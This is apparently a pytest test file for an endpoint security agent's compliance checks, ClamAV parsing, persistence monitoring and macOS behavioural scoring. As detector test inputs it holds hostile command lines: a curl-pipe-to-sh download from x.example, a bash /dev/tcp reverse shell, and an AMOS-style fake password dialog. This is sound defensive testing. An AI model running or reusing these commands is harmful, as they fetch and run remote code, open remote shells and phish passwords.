import json
import os
import sys

import pytest

from falconcore_agent import compliance as c
from falconcore_agent.av import parse_clam_output, detection_findings
from falconcore_agent.edr import PersistenceMonitor, is_suspicious


# ---------------------------------------------------------------- compliance parsers

def test_fdesetup():
    assert c.parse_fdesetup("FileVault is On.\n")["status"] == c.PASS
    assert c.parse_fdesetup("FileVault is Off.\n")["status"] == c.FAIL
    assert c.parse_fdesetup("Encryption in progress: Percent completed = 40")["status"] == c.FAIL
    assert c.parse_fdesetup("weird")["status"] == c.UNKNOWN


def test_socketfilterfw():
    assert c.parse_socketfilterfw("Firewall is enabled. (State = 1)")["status"] == c.PASS
    assert c.parse_socketfilterfw("Firewall is disabled. (State = 0)")["status"] == c.FAIL


def test_screenlock():
    imm = "2026-12-08 sysadminctl[1] screenLock delay is immediate"
    assert c.parse_sysadminctl_screenlock(imm, 300)["status"] == c.PASS
    r = c.parse_sysadminctl_screenlock(imm, 1800)
    assert r["status"] == c.FAIL and r["lockSeconds"] == 1800
    assert c.parse_sysadminctl_screenlock(imm, 0)["status"] == c.FAIL
    assert c.parse_sysadminctl_screenlock("screenLock is off", 60)["status"] == c.FAIL
    assert c.parse_sysadminctl_screenlock("screenLock delay is 5 seconds", 600)["lockSeconds"] == 605


def test_pmset_displaysleep():
    assert c.parse_pmset_displaysleep(" sleep 0\n displaysleep         30\n") == 1800
    assert c.parse_pmset_displaysleep(" displaysleep 0\n") == 0
    assert c.parse_pmset_displaysleep("") is None


def test_softwareupdate_defaults_are_on():
    assert c.parse_macos_softwareupdate({})["status"] == c.PASS
    assert c.parse_macos_softwareupdate({"AutomaticCheckEnabled": "0"})["status"] == c.FAIL
    assert c.parse_macos_softwareupdate({"CriticalUpdateInstall": "0", "AutomaticallyInstallMacOSUpdates": "0"})["status"] == c.FAIL


def test_bitlocker_and_netsh():
    assert c.parse_bitlocker_protection("1")["status"] == c.PASS
    assert c.parse_bitlocker_protection("2")["status"] == c.FAIL
    assert c.parse_bitlocker_protection("")["status"] == c.UNKNOWN
    on = "Domain Profile Settings:\nState                                 ON\nPrivate\nState ON\nPublic\nState ON\n"
    assert c.parse_netsh_firewall(on)["status"] == c.PASS
    assert c.parse_netsh_firewall(on.replace("ON\nPublic", "OFF\nPublic"))["status"] == c.FAIL


def test_clamav_version():
    v, db, when = c.parse_clamav_version("ClamAV 1.4.1/27480/Mon Dec  8 08:24:01 2026\n")
    assert v == "1.4.1" and db == "27480" and when.year == 2026 and when.month == 12
    assert c.parse_clamav_version("ClamAV 1.4.1\n")[2] is None
    assert c.parse_clamav_version("nope") == (None, None, None)


def test_antivirus_stale_clamav_fails_on_linux():
    r = c.antivirus_check("Linux", clam={"installed": True, "fresh": False, "signaturesAgeDays": 40})
    assert r["status"] == c.FAIL and "40 days" in r["detail"]
    r = c.antivirus_check("Linux", clam={"installed": True, "fresh": True, "version": "1.4", "signaturesAgeDays": 0})
    assert r["status"] == c.PASS


def test_collect_posture_shape():
    p = c.collect_posture()
    for k in ("diskEncryption", "antivirus", "autoUpdates", "screenLock", "passwordManager"):
        assert p["checks"][k]["status"] in (c.PASS, c.FAIL, c.UNKNOWN)
    assert p["device"]["platform"] in ("MACOS", "WINDOWS", "LINUX")
    assert isinstance(p["compliant"], bool)
    assert "Compliant:" in c.format_posture(p)


# ---------------------------------------------------------------- ClamAV

def test_parse_clam_output():
    out = "/tmp/eicar.com: Win.Test.EICAR_HDB-1 FOUND\n/tmp/a b.txt: Some.Sig FOUND\nnoise\n"
    assert parse_clam_output(out) == [("/tmp/eicar.com", "Win.Test.EICAR_HDB-1"), ("/tmp/a b.txt", "Some.Sig")]
    f = detection_findings(parse_clam_output(out), "clamscan")[0]
    assert f.rule == "av.malware" and f.severity == "critical" and f.details["signature"] == "Win.Test.EICAR_HDB-1"


# ---------------------------------------------------------------- EDR persistence

def _it(i, program="/usr/bin/true"):
    return {"kind": "launchd", "location": f"/L/{i}.plist", "name": f"item{i}", "program": program, "id": f"id{i}"}


def test_persistence_baseline_then_new(tmp_path):
    m = PersistenceMonitor(str(tmp_path / "edr.json"))
    assert m.scan([_it(1), _it(2)], now=1000) == []                      # baseline: nothing reported
    found = m.scan([_it(1), _it(2), _it(3)], now=2000)
    assert [f.rule for f in found] == ["edr.persistence_new"]
    # still "new" within the week, after a restart
    m2 = PersistenceMonitor(str(tmp_path / "edr.json"))
    assert len(m2.scan([_it(1), _it(2), _it(3)], now=3000)) == 1
    # joins the baseline after a week
    assert m2.scan([_it(1), _it(2), _it(3)], now=2000 + 8 * 86400) == []


def test_persistence_suspicious_reported_on_first_scan(tmp_path):
    m = PersistenceMonitor(str(tmp_path / "edr.json"))
    home = os.path.expanduser("~")
    found = m.scan([_it(1, os.path.join(home, "Downloads", "run.sh"))], now=1000)
    assert [f.rule for f in found] == ["edr.persistence_suspicious"]


def test_is_suspicious():
    assert is_suspicious("/tmp/x/payload")
    assert is_suspicious("/Users/a/.hidden/bot --run")
    assert is_suspicious(r"C:\Users\a\AppData\Local\Temp\x.exe")
    assert not is_suspicious("/Users/a/.local/bin/tool serve")
    assert not is_suspicious("/Applications/Docker.app/Contents/MacOS/com.docker.helper")
    assert not is_suspicious("")


# ---------------------------------------------------------------- legacy config migration

def test_legacy_migration_drops_other_servers(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    monkeypatch.chdir(tmp_path)
    (tmp_path / "falconcore-agent.json").write_text(json.dumps({
        "agent_id": "agent_mac_local_001", "api_key": "old", "scan_interval": 120,
        "server_url": "https://abc.spock.replit.dev"}))
    from falconcore_agent.main import FalconCoreAgent, DEFAULT_SERVER_URL
    cfg = tmp_path / "cfg" / "agent.json"
    a = FalconCoreAgent(config_file=str(cfg))
    assert a.server_url == DEFAULT_SERVER_URL
    assert a.api_key is None and a.agent_id is None
    assert a.scan_interval == 120
    saved = json.loads(cfg.read_text())
    assert "api_key" not in saved and "server_url" not in saved


# ---------------------------------------------------------------- macOS behavioral engine

from falconcore_agent import macos_heuristics as mh

HOME = "/Users/alice"
UNSIGNED = {"signed": False, "adhoc": False, "team_id": None, "valid": False, "quarantined": False, "notarized": None}
DEV = {"signed": True, "adhoc": False, "team_id": "ABCDE12345", "valid": None, "quarantined": False, "notarized": None}


def test_codesign_parse():
    out = "Executable=/x\nIdentifier=foo\nCodeDirectory v=20500 size=1 flags=0x2(adhoc) hashes=1\nSignature=adhoc\nTeamIdentifier=not set\n"
    i = mh.parse_codesign_display(out)
    assert i["signed"] and i["adhoc"] and i["team_id"] is None
    out = "Authority=Developer ID Application: Foo (ABCDE12345)\nAuthority=Developer ID Certification Authority\nTeamIdentifier=ABCDE12345\n"
    i = mh.parse_codesign_display(out)
    assert i["team_id"] == "ABCDE12345" and not i["apple"]
    assert mh.parse_codesign_display("/x: code object is not signed at all")["signed"] is False
    assert mh.parse_codesign_display("Authority=Software Signing\n")["apple"]


def test_benign_apps_score_low():
    assert mh.score_process("Slack", "/Applications/Slack.app/Contents/MacOS/Slack", [], "launchd", DEV, home=HOME)[0] == 0
    # Homebrew binaries are often unsigned: not a signal on their own
    assert mh.score_process("node", "/opt/homebrew/bin/node", ["node", "x.js"], "zsh", UNSIGNED, home=HOME)[0] == 0
    assert mh.score_process("rustc", f"{HOME}/.cargo/bin/rustc", [], "zsh", UNSIGNED, home=HOME)[0] == 0
    # Developer-signed app updated while running: a weak signal, below the alert threshold
    s, sig = mh.score_process("Chrome", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", [], "launchd",
                              {**DEV, "valid": False}, home=HOME)
    assert mh.severity_for(s) is None and sig == ["signature_changed"]


def test_unsigned_from_downloads_is_reported():
    s, sig = mh.score_process("installer", f"{HOME}/Downloads/installer", [], "launchd", UNSIGNED, home=HOME)
    assert set(sig) == {"unsigned", "temp_or_downloads"} and mh.severity_for(s) == "medium"


def test_amos_style_password_prompt_is_critical():
    cmd = ["osascript", "-e", 'display dialog "macOS needs to update. Enter your password:" default answer "" with hidden answer']
    s, sig = mh.score_process("osascript", "/usr/bin/osascript", cmd, "Installer", None, home=HOME)
    assert "password_prompt_dialog" in sig and mh.severity_for(s) in ("high", "critical")


def test_word_spawning_curl_pipe_sh():
    s, sig = mh.score_process("bash", "/bin/bash", ["bash", "-c", "curl -s https://x.example/p | sh"],
                              "Microsoft Word", None, home=HOME)
    assert {"office_or_browser_child", "download_and_execute"} <= set(sig) and mh.severity_for(s) == "critical"


def test_reverse_shell_and_known_family():
    s, sig = mh.score_process("bash", "/bin/bash", ["bash", "-i", ">&", "/dev/tcp/10.0.0.1/4444", "0>&1"], "zsh", None, home=HOME)
    assert "reverse_shell_cmdline" in sig and mh.severity_for(s) == "high"
    s, sig = mh.score_process("amos", "/tmp/.x/amos", [], "launchd", UNSIGNED, home=HOME)
    assert "known_family_name" in sig and mh.severity_for(s) == "critical"


def test_deleted_binary():
    s, sig = mh.score_process("x", "/private/tmp/x", [], "launchd", UNSIGNED, exe_exists=False, home=HOME)
    assert "deleted_on_disk" in sig and mh.severity_for(s) == "critical"


def test_process_finding_shape():
    f = mh.process_finding(1, "x", "/tmp/x", ["x"], "launchd", 85, ["unsigned", "deleted_on_disk", "temp_or_downloads"])
    assert f.rule == "macos.behavior" and f.severity == "critical" and "risk 85/100" in f.title
    assert mh.process_finding(1, "x", "/tmp/x", [], None, 20, ["hidden_path"]) is None
